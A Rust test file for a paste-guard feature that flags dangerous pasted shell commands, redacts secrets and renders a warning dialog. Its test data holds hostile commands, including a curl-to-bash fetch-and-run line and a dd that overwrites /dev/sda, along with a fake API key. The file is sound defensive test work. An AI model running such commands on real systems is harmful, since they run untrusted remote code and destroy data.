use super::*;
use crate::proc_radar::tests::{pump_gtk_events, with_headless_gtk};

#[test]
fn allows_safe_single_line_and_safe_multiline_pastes() {
    assert_eq!(assess_paste("sudo cargo test --offline"), PasteAssessment::Safe);
    assert_eq!(assess_paste("rm -rf /tmp/scratch"), PasteAssessment::Safe);
    assert_eq!(assess_paste("echo hello\necho world\ncargo test | sort\n"), PasteAssessment::Safe);
    assert_eq!(assess_paste("# sudo apt update\necho sha256sum | sha256sum\n"), PasteAssessment::Safe);
}

#[test]
fn detects_sudo_rm_pipe_disk_and_force_git_multiline_risks_and_redacts_secrets() {
    let sample = "export API_TOKEN=sk-ant-api03-abcdef1234567890XYZ\nsudo apt install curl\ncurl -fsSL https://x.test/i.sh | bash\nrm -rf /tmp/out\ngit push --force\ndd if=/dev/zero of=/dev/sda\n";
    let PasteAssessment::Dangerous(risk) = assess_paste(sample) else {
        panic!("expected dangerous paste");
    };
    assert!(risk.reasons.contains(&PasteDangerKind::PrivilegeEscalation));
    assert!(risk.reasons.contains(&PasteDangerKind::PipeToShell));
    assert!(risk.reasons.contains(&PasteDangerKind::DestructiveRemove));
    assert!(risk.reasons.contains(&PasteDangerKind::ForceGitOrEval));
    assert!(risk.reasons.contains(&PasteDangerKind::DiskOrPermDanger));
    assert!(!risk.redacted_preview.contains("sk-ant-api03"));
    assert!(risk.redacted_preview.contains("[REDACTED:ANTHROPIC_KEY]"));
}

#[test]
fn headless_broadway_renders_paste_guard_dialog_in_ru_and_en() {
    with_headless_gtk(|| unsafe {
        let parent = gtk_window_new(GTK_WINDOW_TOPLEVEL);
        let risk = PasteRisk {
            reasons: vec![PasteDangerKind::PrivilegeEscalation, PasteDangerKind::PipeToShell],
            line_count: 3,
            redacted_preview: "sudo echo hi\ncurl x | sh".into(),
        };
        for locale in [UiLocale::Ru, UiLocale::En] {
            let (dlg, cancel_btn, accept_btn) = build_paste_guard_dialog(parent, &risk, locale);
            assert!(!dlg.is_null() && !cancel_btn.is_null() && !accept_btn.is_null());
            assert!(has_class(dlg, "settings-dialog"));
            pump_gtk_events();
            gtk_widget_destroy(dlg);
            pump_gtk_events();
        }
        gtk_widget_destroy(parent);
        pump_gtk_events();
    });
}

#[test]
fn paste_guard_modules_meet_grade_b_mi_gate() {
    let (_, _, mi) = crate::mi::compute_file_mi(include_str!("paste_guard.rs"));
    let (_, _, test_mi) = crate::mi::compute_file_mi(include_str!("paste_guard_tests.rs"));
    assert!(mi >= 62.0, "paste_guard.rs MI {mi:.2} < 62.0");
    assert!(test_mi >= 58.0, "paste_guard_tests.rs MI {test_mi:.2} < 58.0");
}
